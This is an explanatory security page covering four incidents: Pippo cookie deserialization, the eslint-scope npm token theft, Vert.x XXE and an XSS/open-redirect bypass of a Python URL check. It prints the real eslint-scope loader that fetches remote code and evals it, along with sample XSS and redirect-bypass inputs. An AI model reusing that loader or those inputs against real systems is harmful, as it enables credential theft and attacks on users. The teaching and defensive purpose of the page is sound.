---
title: Security Bugs and Incident Case Studies
description: "Four security bugs taken apart: Java deserialization in Pippo, the eslint-scope npm compromise, XXE in Eclipse Vert.x and reflected XSS through a URL safety check."
date: 2022-05-25
lastVerified: 2027-01-02
tags: ["web-foundations", "security"]
---
# Security Bugs and Incident Case Studies

Four real failure shapes, each small enough to read in one sitting: trusting serialized bytes, trusting a dependency, trusting an XML parser's defaults and trusting a URL parser to agree with a browser. The general fixes are collected in [OWASP Vulnerability Notes](owasp-vulnerability-notes.md).

## Unchecked deserialization in Pippo 1.11.0

[CVE-2018-18628](https://www.cve.org/CVERecord?id=CVE-2018-18628). Pippo, a small Java web framework, offered a session store that kept the session on the client: the `SessionData` object was Java-serialized, Base64-encoded and put in the `PIPPO_SESSION` cookie. Anything in a cookie is attacker-controlled.

### The vulnerable code

From [`SerializationSessionDataTranscoder.java`](https://github.com/pippo-java/pippo/blob/233c515476ccfba9d4080a19a7f73c1dad22d248/pippo-session-parent/pippo-session/src/main/java/ro/pippo/session/SerializationSessionDataTranscoder.java) (Apache 2.0):

```java
@Override
public SessionData decode(String data) {
    byte[] bytes = Base64.getDecoder().decode(data);
    try (ByteArrayInputStream inputStream = new ByteArrayInputStream(bytes);
            ObjectInputStream objectInputStream = new ObjectInputStream(inputStream)) {
        return (SessionData) objectInputStream.readObject();
    } catch (IOException | ClassNotFoundException e) {
        throw new PippoRuntimeException(e, "Cannot deserialize session. A new one will be created.");
    }
}
```

The cast to `SessionData` looks like a type check, but it happens too late. `readObject()` has already built the whole object graph, and building it runs code: each class's own deserialization hooks. An attacker does not need a malicious class on the server, only a clever arrangement of ordinary ones from the classpath (a *gadget chain*) whose hooks end in something like `ProcessBuilder`. The result is remote code execution from a cookie.

### The fix

The [fix commit](https://github.com/pippo-java/pippo/commit/a82347d9d3358e98c89b48579d4285d807a57cc0) subclasses `ObjectInputStream` and rejects every class not on an allowlist (`SessionData`, `Flash`, `HashMap` and `ArrayList`) before it is instantiated:

```java
protected Class<?> resolveClass(ObjectStreamClass descriptor)
        throws ClassNotFoundException, IOException {
    String className = descriptor.getName();
    ClassFilter classFilter = new ClassFilter();
    if (className != null && className.length() > 0 && !classFilter.isWhiteListed(className)) {
        throw new InvalidClassException("Unauthorized deserialization attempt", descriptor.getName());
    }
    return super.resolveClass(descriptor);
}
```

This breaks gadget chains that need any other class. It does not make the input safe. `HashMap` and `ArrayList` can still be nested or sized to burn CPU and memory, so a crafted cookie remains a denial-of-service tool. Java 9 and later have [serialization filters](https://docs.oracle.com/en/java/javase/17/core/serialization-filtering1.html) that can limit depth, array length and stream size as well as class names.

### Lesson

Do not deserialize untrusted bytes into arbitrary objects. Use a data-only format such as JSON with a schema. If the state must live on the client, sign it (or encrypt it) and verify before parsing. Where legacy code forces native deserialization, allowlist tightly and set resource limits.

## The eslint-scope compromise

On 12 July 2018 an attacker published a malicious `eslint-scope@3.7.2` to npm. The package was a dependency of `babel-eslint` and `webpack`, so it arrived in a great many projects that had never heard of it.

### Timeline

All times UTC, from the [ESLint postmortem](https://eslint.org/blog/2018/07/postmortem-for-malicious-package-publishes/):

| Time | Event |
| :--- | :--- |
| Early morning | Attacker uses a maintainer's password to create an npm token |
| 09:49 | Malicious `eslint-config-eslint@5.0.2` published |
| 10:25 | Attacker unpublishes it |
| 10:40 | Malicious `eslint-scope@3.7.2` published |
| 11:17 | A user reports it in [issue #39](https://github.com/eslint/eslint-scope/issues/39) |
| 12:27 | The payload hosted on Pastebin is taken down |
| 12:37 | npm unpublishes `eslint-scope@3.7.2` |
| 18:42 | npm has revoked all tokens issued before 12:30 |

The maintainer had reused the npm password on other sites and had no two-factor authentication. The likely source of the password was a breach somewhere else entirely.

### How the payload worked

```mermaid
sequenceDiagram
    participant N as npm install
    participant P as postinstall script
    participant B as Pastebin
    participant H as Home directory
    participant A as Analytics services

    N->>P: runs automatically
    P->>B: fetch second stage
    B-->>P: JavaScript, passed to eval
    P->>H: read .npmrc
    P->>A: send token in the Referer header
```

The loader was tiny:

```javascript
https.get({ hostname: "pastebin.com", path: "/raw/XLeVP82h" }, (r) => {
  r.setEncoding("utf8")
  r.on("data", (c) => {
    eval(c)
  })
})
```

The second stage read `~/.npmrc`, which holds npm publish tokens, and smuggled its contents out in the `Referer` header of requests to two web analytics services (Histats and StatCounter). The attacker's dashboard was somebody else's hit counter.

### The attacker's bug

`eval(c)` ran on each *chunk* of the response, not the whole body. When the download arrived in pieces, users saw `SyntaxError: Unexpected end of input` during install, and someone went looking. Detection by the attacker's sloppiness is not a control.

### Impact and lessons

npm [reported](https://blog.npmjs.org/post/175824896885/incident-report-npm-inc-operations-incident-of) that tokens for about 4,500 accounts could have been obtained before it acted, and that it found no evidence any had been obtained or used. A stolen publish token is how one compromised package becomes many.

- Installing a dependency could execute its code, on developer machines and CI runners that hold credentials.
- One maintainer's password hygiene was part of your security boundary.
- Lockfiles limit exposure: projects that did not re-resolve versions during the window did not pick up 3.7.2.
- Two-factor authentication on publishing accounts, and short-lived scoped tokens, shrink the blast radius.

### What has changed since

The idea was later automated. In 2025 the Shai-Hulud worm used stolen npm tokens to publish infected versions of further packages by itself, reaching [over 500 package versions](https://owasp.org/Top10/2025/A03_2025-Software_Supply_Chain_Failures/). The ecosystem has tightened in response: npm added [trusted publishing](https://github.blog/changelog/2025-07-31-npm-trusted-publishing-with-oidc-is-generally-available/) (short-lived OIDC credentials from CI instead of stored tokens), [revoked classic tokens](https://github.blog/changelog/2025-12-09-npm-classic-tokens-revoked-session-based-auth-and-cli-token-management-now-available/), and in npm 12 [stopped running dependency install scripts](https://github.blog/changelog/2026-07-08-npm-install-time-security-and-gat-bypass2fa-deprecation/) unless you approve them.

## XXE in Eclipse Vert.x

[CVE-2018-12544](https://www.cve.org/CVERecord?id=CVE-2018-12544): the XML type validator in the OpenAPI module of Vert.x Web, versions 3.5.0.Beta1 to 3.5.3, created XML parsers with default settings. Fixed in 3.5.4 ([issue #1021](https://github.com/vert-x3/vertx-web/issues/1021)).

### The vulnerable code

Two parsers, both unprotected:

```java
// Parses each value being validated
DocumentBuilder parser = DocumentBuilderFactory.newInstance().newDocumentBuilder();
Document document = parser.parse(value);
this.schemaValidator.validate(new DOMSource(document));

// Builds the validator from the configured XSD
SchemaFactory factory = SchemaFactory.newInstance(XMLConstants.W3C_XML_SCHEMA_NS_URI);
Source xmlSchemaSource = new StreamSource(new StringReader(xmlSchema));
Validator validator = factory.newSchema(xmlSchemaSource).newValidator();
```

Java's XML APIs process DTDs and external references unless told otherwise. That allows file disclosure, server-side request forgery and entity-expansion denial of service. A small trap sits on the second line: `DocumentBuilder.parse(String)` treats its argument as a [URI to load](https://docs.oracle.com/javase/8/docs/api/javax/xml/parsers/DocumentBuilder.html), not as XML text.

### The fix

From the [fix commit](https://github.com/vert-x3/vertx-web/commit/ac8692c618d6180a9bc012a2ac8dbec821b1a973):

```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
dbf.setFeature("http://apache.org/xml/features/nonvalidating/load-external-dtd", false);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);

SchemaFactory factory = SchemaFactory.newInstance(XMLConstants.W3C_XML_SCHEMA_NS_URI);
factory.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, "");
factory.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, "");

// The validator needs the same two restrictions
schemaValidator.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, "");
schemaValidator.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, "");
```

`disallow-doctype-decl` does most of the work; the rest covers parsers and paths it does not reach. An empty string for the two `ACCESS_EXTERNAL_*` properties means no protocol is allowed.

### How exposed was it?

A maintainer's [note on the issue](https://github.com/vert-x3/vertx-web/issues/1021#issuecomment-425358741) narrows it:

> This issue is not affected by user/application input, but only by badly crafted application configuration. Users using the api contracts module with the default settings are not affected, only if explicitly enabled the XML validation and provided a malicious XSD as input.

Worth reading the advisory before the panic. Also worth fixing anyway: configuration has a habit of turning into input.

## Reflected XSS through a URL safety check

A common "redirect back" pattern in Python web apps takes a `url` parameter, checks it and renders it into a link:

```python
from urllib.parse import urlparse, urljoin

def is_safe_url(target):
    ref_url = urlparse(request.host_url)
    test_url = urlparse(urljoin(request.host_url, target))
    return test_url.scheme in ("http", "https") and ref_url.netloc == test_url.netloc
```

```html
<a href={{ return_url }}>Back</a>
```

The intent is sensible: same host, HTTP(S) only, so no `javascript:` URLs. There are two separate holes.

### Hole 1: the unquoted attribute

`/x onmouseover=alert(1)` is a perfectly good relative path on your own host, so it passes. Without quotes, the space ends the `href` value and `onmouseover` becomes a new attribute. Template auto-escaping does not help, because nothing here needs escaping: no quotes, no angle brackets.

### Hole 2: two parsers, two answers

The check asks Python what the URL means, but the browser is the one that follows it. With a base of `https://app.example/`:

| Input | Passes the check | Browser goes to |
| :--- | :--- | :--- |
| `//evil.com` | No | (rejected) |
| `/\evil.com` | Yes | `https://evil.com/` |
| `///evil.com` | Yes | `https://evil.com/` |
| `javascript:alert(1)` | No | (rejected) |

Browsers follow the [WHATWG URL standard](https://url.spec.whatwg.org/), which treats backslashes as slashes in HTTP URLs and skips extra leading slashes. Python's `urllib.parse` does neither. That gap is an open redirect.

### Fix

Quote the attribute, and accept only something that is unambiguously a local path:

```python
def is_safe_path(target):
    if not target or not target.startswith("/") or target.startswith("//"):
        return False
    return "\\" not in target and all(ord(c) > 0x1F for c in target)
```

```html
<a href="{{ return_url }}">Back</a>
```

If the set of destinations is known, an allowlist beats any amount of parsing. Django ships a vetted helper for this, `url_has_allowed_host_and_scheme`.

## Common threads

- The input that hurt was data someone assumed was only data: a cookie, a downloaded script, a schema, a query parameter.
- The dangerous behaviour was a default: native deserialization, install scripts, DTD processing.
- Fixes that *remove* a capability (no arbitrary classes, no DTDs, no absolute URLs) age better than filters that try to spot bad values.
